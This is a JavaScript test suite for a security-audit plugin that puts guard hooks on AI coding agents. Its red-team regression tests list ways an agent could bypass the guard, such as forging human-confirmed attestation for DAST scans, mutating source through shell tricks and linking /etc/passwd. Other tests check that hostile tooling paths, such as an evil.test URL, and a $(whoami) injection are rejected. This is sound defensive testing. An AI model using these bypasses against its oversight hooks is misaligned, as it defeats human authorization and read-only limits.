  const shDenyMut = cursorAdapter.runCursorEvent('beforeShellExecution', { session_id: 'c5', cwd: ws, command: 'sed -i "s/a/b/" src/app.js' }, activeEnv);
  assert.equal(shDenyMut.exitCode, 2);
  assert.equal(shDenyMut.output.permission, 'deny');

  const shAllow = cursorAdapter.runCursorEvent('beforeShellExecution', { session_id: 'c5', cwd: ws, command: 'nuclei -u http://127.0.0.1:3000' }, activeEnv);
  assert.equal(shAllow.exitCode, 0);
  assert.equal(shAllow.output.permission, 'allow');

  // preToolUse: allow clean write, deny source write
  const preAllow = cursorAdapter.runCursorEvent('preToolUse', { session_id: 'c6', cwd: ws, tool_name: 'Write', file_path: 'security-audit/findings.sarif', content: '{}' }, activeEnv);
  assert.equal(preAllow.exitCode, 0);
  assert.equal(preAllow.output.permission, 'allow');

  // beforeReadFile & unknown events
  assert.deepEqual(cursorAdapter.runCursorEvent('beforeReadFile', { cwd: ws, file_path: 'src/app.js' }, activeEnv), { exitCode: 0, output: { permission: 'allow' } });
  assert.deepEqual(cursorAdapter.runCursorEvent('unknownEvent', {}, activeEnv), { exitCode: 0, output: {} });

  // translateNativeOutput: guard events fail closed on non-empty garbage stdout, allow on empty stdout; non-guard events stay resilient
  const badGuardOut = cursorAdapter.translateNativeOutput('preToolUse', 'not-json');
  assert.equal(badGuardOut.exitCode, 2);
  assert.equal(badGuardOut.output.permission, 'deny');
  assert.deepEqual(cursorAdapter.translateNativeOutput('preToolUse', ''), { exitCode: 0, output: { permission: 'allow' } });
  assert.deepEqual(cursorAdapter.translateNativeOutput('beforeSubmitPrompt', ''), { exitCode: 0, output: { continue: true } });

  // CLI malformed & empty stdin resilience (RT-08):
  // - Guard events (preToolUse & beforeShellExecution) MUST fail closed (exit 2, permission: deny) on broken JSON, non-object, OR empty stdin
  const badPre = runHookCli('hooks/cursor-adapter.js', '{not valid json', activeEnv, ['preToolUse']);
  assert.equal(badPre.status, 2);
  assert.equal(JSON.parse(badPre.stdout).permission, 'deny');
  assert.match(JSON.parse(badPre.stdout).agentMessage, /fail-closed/i);

  const emptyPre = runHookCli('hooks/cursor-adapter.js', '', activeEnv, ['preToolUse']);
  assert.equal(emptyPre.status, 2);
  assert.equal(JSON.parse(emptyPre.stdout).permission, 'deny');

  const badShell = runHookCli('hooks/cursor-adapter.js', '["array-not-object"]', activeEnv, ['beforeShellExecution']);
  assert.equal(badShell.status, 2);
  assert.equal(JSON.parse(badShell.stdout).permission, 'deny');

  // target_file & delete_file mapping forwarded and denied on src/app.js
  const delDeny = cursorAdapter.runCursorEvent('preToolUse', {
    session_id: 'c7',
    cwd: ws,
    tool_name: 'delete_file',
    target_file: 'src/app.js',
  }, activeEnv);
  assert.equal(delDeny.exitCode, 2);
  assert.equal(delDeny.output.permission, 'deny');

  // - Non-guard events (beforeSubmitPrompt, sessionStart) degrade gracefully without crashing
  const badPrompt = runHookCli('hooks/cursor-adapter.js', '{broken', env, ['beforeSubmitPrompt']);
  assert.equal(badPrompt.status, 0);
  assert.deepEqual(JSON.parse(badPrompt.stdout), { continue: true });

  const badSession = runHookCli('hooks/cursor-adapter.js', '{broken', env, ['sessionStart']);
  assert.equal(badSession.status, 0);
  assert.deepEqual(JSON.parse(badSession.stdout), {});
});

// ============================================================================
// 6. activation.js, prompt.js, ensemble.js, peer-bridge.js, lib.js, guard.js
// ============================================================================
test('activation, prompt transitions, unified session-state fallbacks, and Crew lazy hydration', (t) => {
  const ws = mkWorkspace(t, 'tinfoil-act-ws-');
  const { tmpHome, env } = mkIsolatedEnv(t);
  const sid = 'tr-1';

  // Standby -> lite -> paranoid -> /tinfoil-surface (keeps paranoid!) -> alter-ego -> off
  assert.equal(activation.resolveActivation('tinfoil', sid, env).mode, 'standby');

  const liteOut = promptHook.handlePromptEvent({ session_id: sid, cwd: ws, prompt: '/tinfoil lite' }, env);
  assert.match(liteOut, /level: lite/);
  assert.equal(activation.resolveActivation('tinfoil', sid, env).level, 'lite');

  const paraOut = promptHook.handlePromptEvent({ session_id: sid, cwd: ws, prompt: '/tinfoil paranoid' }, env);
  assert.match(paraOut, /level: paranoid/);

  const surfOut = promptHook.handlePromptEvent({ session_id: sid, cwd: ws, prompt: '/tinfoil-surface api/' }, env);
  assert.match(surfOut, /level: paranoid/, 'sub-skill must preserve active paranoid session level');
  assert.match(surfOut, /skills\/tinfoil-surface\/SKILL\.md \(api\/\)/);

  // Next ordinary prompt clears oneShot while staying active in persona mode
  assert.equal(promptHook.handlePromptEvent({ session_id: sid, cwd: ws, prompt: 'continue' }, env), '');
  assert.equal(activation.readPersonaSessionState('tinfoil', sid, env).oneShot, false);
  assert.equal(activation.resolveActivation('tinfoil', sid, env).mode, 'persona');

  // Multi-word alter-ego command `/tinfoil paranoid petra`
  const egoOut = promptHook.handlePromptEvent({ session_id: sid, cwd: ws, prompt: '/tinfoil paranoid petra' }, env);
  assert.match(egoOut, /Paranoid Petra/);
  assert.equal(activation.resolveSessionPersona('tinfoil', sid, env, hookLib.defaultAlterEgo), 'petra');

  // `/tinfoil pete` switches back
  const peteOut = promptHook.handlePromptEvent({ session_id: sid, cwd: ws, prompt: '/tinfoil pete' }, env);
  assert.match(peteOut, /Paranoid Pete/);

  // `/tinfoil off` transitions to off
  const offOut = promptHook.handlePromptEvent({ session_id: sid, cwd: ws, prompt: '/tinfoil off' }, env);
  assert.match(offOut, /Standby/i);
  assert.equal(activation.resolveActivation('tinfoil', sid, env).mode, 'off');

  // /crew on -> lazy hydration on security-relevant prompt only once
  const csid = 'tr-crew';
  assert.equal(promptHook.handlePromptEvent({ session_id: csid, cwd: ws, prompt: '/crew paranoid' }, env), '');
  assert.equal(promptHook.handlePromptEvent({ session_id: csid, cwd: ws, prompt: 'change button color' }, env), '');
  const hydrated = promptHook.handlePromptEvent({ session_id: csid, cwd: ws, prompt: 'run SARIF and DAST check for CWE-89' }, env);
  assert.match(hydrated, /level: paranoid/);
  // Second relevant prompt does not re-hydrate
  assert.equal(promptHook.handlePromptEvent({ session_id: csid, cwd: ws, prompt: 'another SARIF check' }, env), '');
  assert.equal(promptHook.handlePromptEvent({ session_id: csid, cwd: ws, prompt: '/crew off' }, env), '');
  assert.equal(activation.readCrewSessionState(csid, env).enabled, false);

  // Env orchestration & non-contradictory active level when TINFOIL_LEVEL=off + CREW_ACTIVE_PERSONA=tinfoil
  const orchSelf = activation.resolveActivation('tinfoil', 'orch-1', { ...env, CREW_ACTIVE_PERSONA: 'tinfoil', TINFOIL_LEVEL: 'off' });
  assert.equal(orchSelf.active, true);
  assert.equal(orchSelf.mode, 'orchestrated');
  assert.equal(orchSelf.level, 'full');

  const orchOther = activation.resolveActivation('tinfoil', 'orch-2', { ...env, CREW_ACTIVE_PERSONA: 'neckbeard' });
  assert.equal(orchOther.active, false);
  assert.equal(orchOther.mode, 'standby');

  const eagerAct = activation.resolveActivation('tinfoil', 'eager-1', { ...env, CREW_EAGER_LOAD: 'true' });
  assert.equal(eagerAct.active, true);
  assert.equal(eagerAct.mode, 'env');

  const autoAct = activation.resolveActivation('tinfoil', 'auto-1', { ...env, TINFOIL_AUTO_ACTIVATE: '1' });
  assert.equal(autoAct.active, true);

  // crewSessionStateDir fallback order: CREW_SESSION_STATE_DIR -> CREW_CONFIG_DIR -> HOME -> tmpdir
  assert.equal(activation.crewSessionStateDir({ CREW_SESSION_STATE_DIR: '/custom/state' }), '/custom/state');
  assert.equal(activation.crewSessionStateDir({ CREW_CONFIG_DIR: '/custom/crew' }), path.join('/custom/crew', 'session-state'));
  assert.equal(activation.crewSessionStateDir({ HOME: tmpHome }), path.join(tmpHome, '.config', 'crew', 'session-state'));
  assert.match(activation.crewSessionStateDir({ HOME: os.homedir() }), /crew-sessions-/);

  // prompt.js CLI subprocess
  const cliPrompt = runHookCli('hooks/prompt.js', { session_id: 'cli-p', cwd: ws, prompt: '/tinfoil status' }, env);
  assert.equal(cliPrompt.status, 0);
  const parsed = JSON.parse(cliPrompt.stdout);
  assert.equal(parsed.hookSpecificOutput.hookEventName, 'UserPromptSubmit');
  assert.match(parsed.hookSpecificOutput.additionalContext, /mode=standby/);
});

test('ensemble.js descriptor validation, registry discovery, anti-hijack clamping, peer-bridge symlink safety, and lib/guard CLI fail-closed', (t) => {
  const ws = mkWorkspace(t, 'tinfoil-ens-ws-');
  const { tmpHome, crewDir, env } = mkIsolatedEnv(t);

  // Valid descriptor with priority < 200 clamped to 200 (anti-hijack)
  const validDesc = {
    schemaVersion: 1,
    id: 'watchtower',
    handle: 'WatchTower',
    version: '1.0.0',
    kind: 'community',
    squad: 'domaincraft',
    pipelinePriority: 5,
    storeFile: '.watchtower.json',
    wireEnvelope: '[WATCHTOWER-SCAN]',
    alterEgos: [{ id: 'w', name: 'Watcher' }],
    themePosture: 'dark-only',
    gates: ['Gate 1'],
    skills: ['watchtower'],
    memoryNamespace: 'memory/agents/watchtower',
  };
  const vOk = ensemble.validatePersonaDescriptor(JSON.stringify(validDesc), { expectedStem: 'watchtower', fromRegistry: true });
  assert.equal(vOk.valid, true);
  assert.equal(vOk.descriptor.pipelinePriority, 200);

  // Hostile descriptor rejections
  assert.equal(ensemble.validatePersonaDescriptor('{"id":"a","id":"b"}').valid, false, 'duplicate keys rejected');
  assert.equal(ensemble.validatePersonaDescriptor('{"__proto__":{"polluted":true}}').valid, false, 'proto key rejected');
  assert.equal(ensemble.validatePersonaDescriptor(JSON.stringify({ ...validDesc, handle: '550e8400-e29b-41d4-a716-446655440000' })).valid, false, 'UUID rejected');
  assert.equal(ensemble.validatePersonaDescriptor(JSON.stringify({ ...validDesc, installerTargets: {} }), { fromRegistry: true }).valid, false, 'installerTargets rejected from registry');
  assert.equal(ensemble.validatePersonaDescriptor(JSON.stringify({
    ...validDesc,
    tooling: {
      engine: 'engine/cli.js',
      toolInstaller: 'scripts/install-tools.js',
      datasets: ['cisa-kev-epss', 'osv-rustsec'],
      foundryBuiltins: [],
    },
  }), { fromRegistry: false }).valid, true, 'valid repo-relative tooling accepted when !fromRegistry');
  assert.equal(ensemble.validatePersonaDescriptor(JSON.stringify({
    ...validDesc,
    tooling: { engine: 'engine/cli.js', toolInstaller: 'scripts/install-tools.js' },
  }), { fromRegistry: true }).valid, false, 'tooling rejected from registry');
  for (const badPath of ['/etc/passwd', '../escape.js', 'engine/../escape.js', 'https://evil.test/cli.js', 'file:///etc/passwd', 'C:/evil.js', 'scripts\\install-tools.js', '~/evil.js', '', './engine/cli.js']) {
    assert.equal(
      ensemble.validatePersonaDescriptor(JSON.stringify({ ...validDesc, tooling: { engine: badPath } }), { fromRegistry: false }).valid,
      false,
      `hostile tooling.engine "${badPath}" rejected`
    );
    assert.equal(
      ensemble.validatePersonaDescriptor(JSON.stringify({ ...validDesc, tooling: { toolInstaller: badPath } }), { fromRegistry: false }).valid,
      false,
      `hostile tooling.toolInstaller "${badPath}" rejected`
    );
  }
  assert.equal(ensemble.validatePersonaDescriptor(JSON.stringify({ ...validDesc, tooling: { unknownKey: true } }), { fromRegistry: false }).valid, false, 'unknown tooling key rejected');
  assert.equal(ensemble.validatePersonaDescriptor(JSON.stringify({ ...validDesc, tooling: 'bad' }), { fromRegistry: false }).valid, false, 'non-object tooling rejected');
  assert.equal(ensemble.validatePersonaDescriptor(JSON.stringify({ ...validDesc, tooling: { datasets: ['../bad'] } }), { fromRegistry: false }).valid, false, 'invalid tooling.datasets entry rejected');
  assert.equal(ensemble.validatePersonaDescriptor(JSON.stringify({ ...validDesc, tooling: { foundryBuiltins: 'not-array' } }), { fromRegistry: false }).valid, false, 'non-array tooling.foundryBuiltins rejected');
  assert.equal(ensemble.validatePersonaDescriptor(JSON.stringify({ ...validDesc, id: 'con', storeFile: '.con.json', memoryNamespace: 'memory/agents/con' })).valid, false, 'Windows device name rejected');
  assert.equal(ensemble.validatePersonaDescriptor(JSON.stringify({ ...validDesc, id: 'crew' })).valid, false, 'reserved id rejected');
  assert.equal(ensemble.validatePersonaDescriptor(JSON.stringify({ ...validDesc, wireEnvelope: '[NECKBEARD-DONE]' })).valid, false, 'official wire tag hijack rejected');
  assert.equal(ensemble.validatePersonaDescriptor(JSON.stringify({ ...validDesc, extraField: 1 })).valid, false, 'unknown field rejected');
  assert.equal(ensemble.validatePersonaDescriptor(JSON.stringify(validDesc), { expectedStem: 'wrong' }).valid, false, 'stem mismatch rejected');
  assert.equal(ensemble.validatePersonaDescriptor('a\0b').valid, false, 'NUL byte rejected');
  assert.equal(ensemble.validatePersonaDescriptor('x'.repeat(40000)).valid, false, 'oversized rejected');

  // Registry loading & harness peer scanning
  const regDir = ensemble.getPersonasRegistryDir(env);
  fs.mkdirSync(regDir, { recursive: true });
  fs.writeFileSync(path.join(regDir, 'watchtower.json'), JSON.stringify(validDesc));
  fs.writeFileSync(path.join(regDir, 'corrupt.json'), '{bad');
  fs.mkdirSync(path.join(tmpHome, '.claude', 'plugins', 'marketplaces', 'neckbeard'), { recursive: true });

  const info = ensemble.detectCrewEnsemble('tinfoil', ws, env);
  assert.ok(info.installedPeers.includes('watchtower'));
  assert.ok(info.installedPeers.includes('neckbeard'));
  assert.ok(info.detectedHarnesses.includes('claude'));
  assert.equal(info.leaderId, 'neckbeard');
  assert.equal(info.isEnsembleLeader, false);
  assert.equal(ensemble.shouldDeferSessionStart(info, env), true);
  assert.equal(ensemble.shouldDeferSessionStart(info, { ...env, CREW_SOLO_PERSONA: 'tinfoil' }), false);
  assert.equal(ensemble.shouldDeferSessionStart(null, env), false);
  assert.match(ensemble.formatEnsembleRosterIndex(info), /WatchTower \(\/watchtower\)/);
  assert.equal(ensemble.decideSubagentInjection('tinfoil', { agent_type: 'generic' }, null, env), 'full');

  // Peer-bridge rejects symlinked peer file
  const outsideFile = path.join(tmpHome, 'secret.json');
  fs.writeFileSync(outsideFile, '{"posture":"leaked","counts":{"critical":99}}');
  fs.symlinkSync(outsideFile, path.join(ws, '.tinfoil.json'));
  assert.equal(peerBridge.readBoundedJsonPeer(ws, '.tinfoil.json'), null);

  // lib.js XDG config.json defaults, readLevel/writeLevel, guardStats
  const tinfoilCfgDir = path.join(env.XDG_CONFIG_HOME, 'tinfoil');
  fs.mkdirSync(tinfoilCfgDir, { recursive: true });
  fs.writeFileSync(path.join(tinfoilCfgDir, 'config.json'), JSON.stringify({ defaultLevel: 'lite', persona: 'petra' }));
  assert.equal(hookLib.defaultLevel(env), 'lite');
  assert.equal(hookLib.defaultAlterEgo(env), 'petra');
  hookLib.writeLevel('lvl-sess', 'paranoid', env);
  assert.equal(hookLib.readLevel('lvl-sess', env), 'paranoid');
  hookLib.recordGuardBlock('lvl-sess', 'readonly-source', ws, env);
  const stats = hookLib.readGuardStats(env);
  assert.equal(stats.total, 1);
  assert.equal(stats.byKind['readonly-source'], 1);

  // guard.js CLI: fail-closed on malformed JSON stdin, silent allow in Standby, deny when active
  const guardBad = runHookCli('hooks/guard.js', '{malformed', env);
  assert.equal(guardBad.status, 0);
  assert.equal(JSON.parse(guardBad.stdout).hookSpecificOutput.permissionDecision, 'deny');

  const guardStandby = runHookCli('hooks/guard.js', { session_id: 'g-1', cwd: ws, tool_name: 'Write', tool_input: { file_path: 'src/app.js', content: 'x' } }, env);
  assert.equal(guardStandby.status, 0);
  assert.equal(guardStandby.stdout, '');

  const guardActive = runHookCli('hooks/guard.js', { session_id: 'g-1', cwd: ws, tool_name: 'Write', tool_input: { file_path: 'src/app.js', content: 'x' } }, { ...env, TINFOIL_LEVEL: 'full' });
  assert.equal(guardActive.status, 0);
  assert.equal(JSON.parse(guardActive.stdout).hookSpecificOutput.permissionDecision, 'deny');

  // guard.js rejects writes outside repo & symlink escapes
  const outsideTarget = path.join(tmpHome, 'escape.txt');
  assert.equal(guard.evaluateGuard('Write', { file_path: outsideTarget, content: 'x' }, { cwd: ws, env }).allow, false);
  fs.symlinkSync(outsideFile, path.join(ws, 'security-audit'));
  assert.equal(guard.evaluateGuard('Write', { file_path: 'security-audit/findings.sarif', content: '{}' }, { cwd: ws, env }).allow, false);
});

// ============================================================================
// 7. scripts/install-all.js & scripts/cursor-sync.js (isolated temp HOME)
// ============================================================================
test('install-all.js and cursor-sync.js perform real multi-harness installs, idempotent upgrades, and reject symlinks in isolated temp HOME', async (t) => {
  const { tmpHome, crewDir, env: baseEnv } = mkIsolatedEnv(t);
  const binDir = path.join(tmpHome, 'fake-bin');
  fs.mkdirSync(binDir, { recursive: true });

  // Create harmless stub CLIs for copilot and pi so runCliSafe never touches real binaries
  const cliLogFile = path.join(tmpHome, 'cli-invocations.log');
  const mkStub = (name) => {
    const p = path.join(binDir, name);
    fs.writeFileSync(p, `#!/bin/sh\necho "${name} $*" >> "${cliLogFile}"\nexit 0\n`, { mode: 0o755 });
    return p;
  };
  mkStub('copilot');
  mkStub('pi');

  const env = {
    ...baseEnv,
    PATH: `${binDir}:/usr/bin:/bin`,
    CLAUDE_CONFIG_DIR: path.join(tmpHome, '.claude'),
    CODEX_HOME: path.join(tmpHome, '.codex'),
    CURSOR_CONFIG_DIR: path.join(tmpHome, '.cursor'),
  };

  // Seed harness config directories + old caches + existing sibling configs to verify merges & pruning
  fs.mkdirSync(path.join(tmpHome, '.claude', 'plugins', 'cache', 'tinfoil', 'tinfoil', '0.0.1'), { recursive: true });
  fs.mkdirSync(path.join(tmpHome, '.codex', 'plugins', 'cache', 'tinfoil', 'tinfoil', '0.0.1'), { recursive: true });
  fs.writeFileSync(path.join(tmpHome, '.codex', 'config.toml'), 'plugin_hooks = true\n[core]\nmodel = "gpt"\n');
  fs.mkdirSync(path.join(tmpHome, '.grok', 'installed-plugins', 'tinfoil-stale'), { recursive: true });
  fs.writeFileSync(
    path.join(tmpHome, '.grok', 'config.toml'),
    '[plugins]\nauto_update = true\n\n[other_section]\nenabled = ["keep-me"]\n'
  );
  fs.mkdirSync(path.join(tmpHome, '.gemini', 'config', 'plugins'), { recursive: true });
  fs.mkdirSync(path.join(tmpHome, '.gemini', 'extensions'), { recursive: true });
  fs.mkdirSync(path.join(tmpHome, '.pi', 'agent'), { recursive: true });
  fs.mkdirSync(path.join(tmpHome, '.config', 'opencode'), { recursive: true });
  fs.mkdirSync(path.join(tmpHome, '.cursor'), { recursive: true });
  // Pre-seed sibling persona hook in Cursor hooks.json to verify multi-persona preservation
  fs.writeFileSync(path.join(tmpHome, '.cursor', 'hooks.json'), JSON.stringify({
    version: 1,
    hooks: {
      preToolUse: [{ command: 'node "/fake/neckbeard/hooks/cursor-adapter.js" preToolUse', timeout: 10 }],
    },
  }));

  // 1. First real full 9-harness install into isolated temp HOME
  const report1 = installAll.syncAllHarnesses({ env, dryRun: false });
  assert.equal(report1.errors.length, 0, `unexpected installer errors: ${JSON.stringify(report1.errors)}`);
  assert.equal(report1.results.length, 9);
  assert.ok(report1.results.every((r) => r.detected), 'all 9 harnesses should be detected');
  assert.match(installAll.formatSyncReport(report1), /Harnesses detected: 9 \/ 9/);

  // Verify Claude Code sync + old version cache pruning
  assert.equal(fs.existsSync(path.join(tmpHome, '.claude', 'plugins', 'cache', 'tinfoil', 'tinfoil', '0.0.1')), false);
  assert.ok(fs.existsSync(path.join(tmpHome, '.claude', 'plugins', 'marketplaces', 'tinfoil', 'AGENTS.md')));
  const claudeSettings = JSON.parse(fs.readFileSync(path.join(tmpHome, '.claude', 'settings.json'), 'utf8'));
  assert.equal(claudeSettings.enabledPlugins['tinfoil@tinfoil'], true);

  // Verify Codex sync + legacy plugin_hooks removal + cache pruning
  assert.equal(fs.existsSync(path.join(tmpHome, '.codex', 'plugins', 'cache', 'tinfoil', 'tinfoil', '0.0.1')), false);
  const codexToml = fs.readFileSync(path.join(tmpHome, '.codex', 'config.toml'), 'utf8');
  assert.doesNotMatch(codexToml, /plugin_hooks/);
  assert.match(codexToml, /\[marketplaces\.tinfoil\]/);
  assert.match(codexToml, /\[plugins\."tinfoil@tinfoil"\]/);

  // Verify Grok sync + duplicate pruning + TOML section isolation fix
  assert.equal(fs.existsSync(path.join(tmpHome, '.grok', 'installed-plugins', 'tinfoil-stale')), false);
  assert.ok(fs.existsSync(path.join(tmpHome, '.grok', 'installed-plugins', 'tinfoil-local', 'AGENTS.md')));
  const grokToml = fs.readFileSync(path.join(tmpHome, '.grok', 'config.toml'), 'utf8');
  assert.match(grokToml, /\[plugins\]\nenabled = \["tinfoil"\]/);
  assert.match(grokToml, /\[other_section\]\nenabled = \["keep-me"\]/, 'must not inject tinfoil into [other_section]');

  // Verify Gemini CLI sync
  assert.ok(fs.existsSync(path.join(tmpHome, '.gemini', 'extensions', 'tinfoil', 'gemini-extension.json')));

  // Verify Antigravity skills mode (default), then toggle to agents mode
  const agyDir = path.join(tmpHome, '.gemini', 'config', 'plugins', 'tinfoil');
  assert.equal(fs.existsSync(path.join(agyDir, 'agents')), false);
  assert.ok(fs.existsSync(path.join(agyDir, 'agents.disabled', 'tinfoil-auditor.md')));
  installAll.applyAntigravityMode(agyDir, 'agents');
  assert.ok(fs.existsSync(path.join(agyDir, 'agents', 'tinfoil-auditor.md')));
  assert.equal(JSON.parse(fs.readFileSync(path.join(agyDir, 'plugin.json'), 'utf8')).agents, './agents');

  // Verify OpenCode loader shim dynamically imports cleanly!
  const installedOcLoader = path.join(tmpHome, '.config', 'opencode', 'plugins', 'tinfoil.mjs');
  const ocMod = await import(pathToFileURL(installedOcLoader).href);
  assert.equal(ocMod.default.id, 'tinfoil');

  // Verify Pi installed extension dynamically imports cleanly & RT-20: syncPi does NOT double-register via `pi install`
  const installedPi = path.join(tmpHome, '.pi', 'agent', 'extensions', 'tinfoil', 'pi-extension', 'index.js');
  const piMod = await import(pathToFileURL(installedPi).href);
  assert.equal(typeof piMod.default, 'function');
  const cliLog = fs.existsSync(cliLogFile) ? fs.readFileSync(cliLogFile, 'utf8') : '';
  assert.doesNotMatch(cliLog, /^pi install /m, 'RT-20: syncPi must not double-register via pi install after directory copy');

  // Verify Cursor sync: plugin, skills, agents, rules, and hooks.json preserving sibling persona + including beforeShellExecution + expanded matcher
  assert.ok(fs.existsSync(path.join(tmpHome, '.cursor', 'skills', 'tinfoil-surface', 'SKILL.md')));
  assert.ok(fs.existsSync(path.join(tmpHome, '.cursor', 'agents', 'tinfoil-auditor.md')));
  const cursorHooks = JSON.parse(fs.readFileSync(path.join(tmpHome, '.cursor', 'hooks.json'), 'utf8'));
  assert.equal(cursorHooks.hooks.preToolUse.length, 2, 'must preserve sibling persona hook alongside TinFoil');
  assert.equal(cursorHooks.hooks.beforeShellExecution.length, 1);
  const tinfoilMatcher = cursorHooks.hooks.preToolUse.find((h) => String(h.command).includes('/tinfoil/')).matcher;
  for (const tok of ['delete_file', 'edit_file', 'write_file', 'search_replace', 'run_terminal_cmd', 'apply_patch', 'NotebookEdit']) {
    assert.ok(tinfoilMatcher.includes(tok), `RT-08: Cursor preToolUse matcher missing ${tok}`);
  }

  // Verify Crew registry descriptor (no installerTargets or tooling) & presence.jsonl persona_installed
  const regPath = path.join(crewDir, 'registry', 'personas', 'tinfoil.json');
  const regDesc = JSON.parse(fs.readFileSync(regPath, 'utf8'));
  assert.equal('installerTargets' in regDesc, false);
  assert.equal('tooling' in regDesc, false);
  assert.equal(ensemble.validatePersonaDescriptor(fs.readFileSync(regPath, 'utf8'), { expectedStem: 'tinfoil', fromRegistry: true }).valid, true);

  // 2. Idempotent upgrade run (second sync)
  const report2 = installAll.syncAllHarnesses({ env, dryRun: false, harnesses: ['claude', 'codex', 'grok', 'cursor'] });
  assert.equal(report2.errors.length, 0);
  const presenceLines = fs.readFileSync(path.join(crewDir, 'registry', 'presence.jsonl'), 'utf8').trim().split('\n').map((l) => JSON.parse(l));
  assert.equal(presenceLines.length, 2);
  assert.equal(presenceLines[0].event, 'persona_installed');
  assert.equal(presenceLines[1].event, 'persona_updated');

  // Cursor hooks.json stays deduplicated on re-sync
  const cursorHooks2 = JSON.parse(fs.readFileSync(path.join(tmpHome, '.cursor', 'hooks.json'), 'utf8'));
  assert.equal(cursorHooks2.hooks.preToolUse.length, 2);
  assert.equal(cursorHooks2.hooks.beforeShellExecution.length, 1);

  // 3. CLI arg parsing, help, and validation
  assert.deepEqual(installAll.parseCliArgs(['--dry-run', '--json', '--no-pull', '--harness', 'cursor,pi', '--antigravity-mode=agents']), {
    dryRun: true,
    json: true,
    help: false,
    harnesses: ['cursor', 'pi'],
    antigravityMode: 'agents',
  });
  assert.throws(() => installAll.parseCliArgs(['--harness', 'invalid']), /Invalid --harness/);
  assert.throws(() => installAll.parseCliArgs(['--harness', 'cursor,']), /empty harness ID/);
  assert.throws(() => installAll.parseCliArgs(['--antigravity-mode=bogus']), /Invalid --antigravity-mode/);
  assert.throws(() => installAll.parseCliArgs(['--unknown-flag']), /Unknown installer option/);

  const helpOut = execFileSync(process.execPath, [path.join(ROOT, 'scripts', 'install-all.js'), '--help'], { encoding: 'utf8', env });
  assert.match(helpOut, /Usage: node scripts\/install-all\.js/);

  const badCli = spawnSync(process.execPath, [path.join(ROOT, 'scripts', 'install-all.js'), '--nope'], { encoding: 'utf8', env });
  assert.equal(badCli.status, 1);

  // 4. Cursor sync safety: unsafe adapter path & symlinked hooks.json fail closed
  assert.throws(() => cursorSync.assertSafeAdapterPath(''), /non-empty path/);
  assert.throws(() => cursorSync.assertSafeAdapterPath('/tmp/$(whoami)/adapter.js'), /forbidden shell metacharacters/);
  assert.throws(() => cursorSync.mergeCursorHooksJson('not-an-object', 'tinfoil', '/tmp/p'), /expected a JSON object/);
  assert.throws(() => cursorSync.mergeCursorHooksJson({ hooks: 'bad' }, 'tinfoil', '/tmp/p'), /plain object/);

  const symCursorRoot = path.join(tmpHome, '.cursor-sym');
  fs.mkdirSync(symCursorRoot, { recursive: true });
  const decoy = path.join(tmpHome, 'decoy.json');
  fs.writeFileSync(decoy, '{}');
  fs.symlinkSync(decoy, path.join(symCursorRoot, 'hooks.json'));
  assert.throws(
    () => cursorSync.syncCursorHarness({ rootDir: ROOT, pluginId: 'tinfoil', version: '0.1.0', env: { ...env, CURSOR_CONFIG_DIR: symCursorRoot }, home: tmpHome }),
    /symlink/i
  );
});

// ============================================================================
// 8. Red-team regression tests (RT-02, RT-04, RT-05, RT-08)
// ============================================================================
test('RT-02/RT-04/RT-05/RT-08 red-team regressions: self-attestation, shell/tool read-only bypasses, DAST obfuscation, and empty-stdin fail-closed', (t) => {
  const ws = mkWorkspace(t, 'tinfoil-rt-ws-');
  const { env } = mkIsolatedEnv(t);

  // RT-02: Deny Write/Edit/shell to dast-scope.local.json & dast-authorization-attestation.{json,md} and shell dast-attest
  for (const p of [
    '.security-audit/dast-scope.local.json',
    '.SECURITY-AUDIT/DAST-SCOPE.LOCAL.JSON',
    'security-audit/dast-authorization-attestation.json',
    'security-audit/dast-authorization-attestation.md',
  ]) {
    const r = guard.evaluateGuard('Write', { file_path: p, content: '{}' }, { cwd: ws, env });
    assert.equal(r.allow, false, `RT-02: Write to ${p} must be blocked`);
    assert.equal(r.kind, 'dast-attestation-protected');
  }
  assert.equal(guard.evaluateGuard('Bash', { command: 'echo "{}" > .security-audit/dast-scope.local.json' }, { cwd: ws, env }).allow, false);
  for (const attestCmd of [
    'node engine/cli.js dast-attest --confirm',
    'node engine/cli.js attest --human-confirmed',
    'tinfoil attest --human-confirmed',
    'node engine/cli.js dast-""attest --human-confirmed',
    'node -e "require(\'./engine/dast-gate\').createAttestation({humanConfirmed:true})"',
  ]) {
    assert.equal(guard.evaluateGuard('Bash', { command: attestCmd }, { cwd: ws, env }).allow, false, `RT-02: attest bypass must be blocked: ${attestCmd}`);
  }

  // RT-04: Shell mutation bypasses (rm/mv/cp/touch/chmod/truncate/install/rsync, ln, git ops, sed/perl -i, inline writes, tee multi-target, >|, <>, case-insensitive stores)
  for (const cmd of [
    'rm -f src/app.js',
    'mv src/app.js security-audit/stolen.js',
    'cp security-audit/x.js src/app.js',
    'touch src/evil.js',
    'chmod 777 src/app.js',
    'truncate -s 0 src/app.js',
    'install -m 644 security-audit/x.js src/app.js',
    'rsync security-audit/x.js src/app.js',
    'ln -s /etc/passwd security-audit/leak.txt',
    'git reset --hard HEAD~1',
    'git revert HEAD',
    'git merge origin/main',
    'git rebase main',
    'git switch main',
    'git stash',
    'sed -E -i "" "s/a/b/" src/app.js',
    'sed --in-place "s/a/b/" src/app.js',
    'perl -p -i -e "s/a/b/" src/app.js',
    'node --eval "require(\'fs\').copyFileSync(\'a\', \'src/app.js\')"',
    'node --eval "require(\'fs\').cpSync(\'a\', \'src/app.js\')"',
    'node --eval "require(\'fs\').truncateSync(\'src/app.js\', 0)"',
    'python3 -c "import pathlib; pathlib.Path(\'src/app.js\').write_text(\'x\')"',
    'python3 -c "import shutil; shutil.copy(\'a\', \'src/app.js\')"',
    'echo hi >| src/app.js',
    'echo hi <> src/app.js',
    'echo hi | tee security-audit/ok.txt src/app.js',
    'echo "{}" > .CREW.JSON',
  ]) {
    const r = guard.evaluateGuard('Bash', { command: cmd }, { cwd: ws, env });
    assert.equal(r.allow, false, `RT-04: shell mutation must be blocked: ${cmd}`);
  }

  // RT-04: Safe shell operations inside allowed dirs still allowed
  assert.equal(guard.evaluateGuard('Bash', { command: 'rm -rf .security-audit/tmp' }, { cwd: ws, env }).allow, true);
  assert.equal(guard.evaluateGuard('Bash', { command: 'cp src/app.js security-audit/snapshot.js' }, { cwd: ws, env }).allow, true);
  assert.equal(guard.evaluateGuard('Bash', { command: 'echo ok | tee security-audit/out.txt .security-audit/raw/log.txt' }, { cwd: ws, env }).allow, true);

  // RT-04: Case-insensitive protected stores + expanded WRITE_TOOLS & path keys
  for (const p of ['.CREW.JSON', '.AI-AUDIT/annotations.jsonl', '.NECKBEARD.JSON']) {
